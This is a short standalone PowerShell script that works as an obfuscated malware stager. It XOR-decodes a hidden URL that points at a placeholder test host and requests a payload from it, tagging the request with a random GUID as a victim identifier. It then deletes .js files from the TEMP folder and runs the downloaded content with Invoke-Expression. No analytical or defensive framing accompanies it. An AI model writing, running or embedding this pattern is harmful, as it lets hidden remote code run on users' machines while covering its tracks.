$k = 95
$e = @(55,43,43,47,44,101,112,112,58,39,62,50,47,51,58,114,59,56,62,113,43,58,44,43,112,110,113,47,55,47)
$u = -join ($e | ForEach-Object { [char]($_ -bxor $k) })
$s = [guid]::NewGuid().ToString()
$c = Invoke-RestMethod -Uri ($u + '?s=' + $s) -UseBasicParsing
Remove-Item -Path "$env:TEMP\*.js" -Force -ErrorAction SilentlyContinue
Invoke-Expression $c
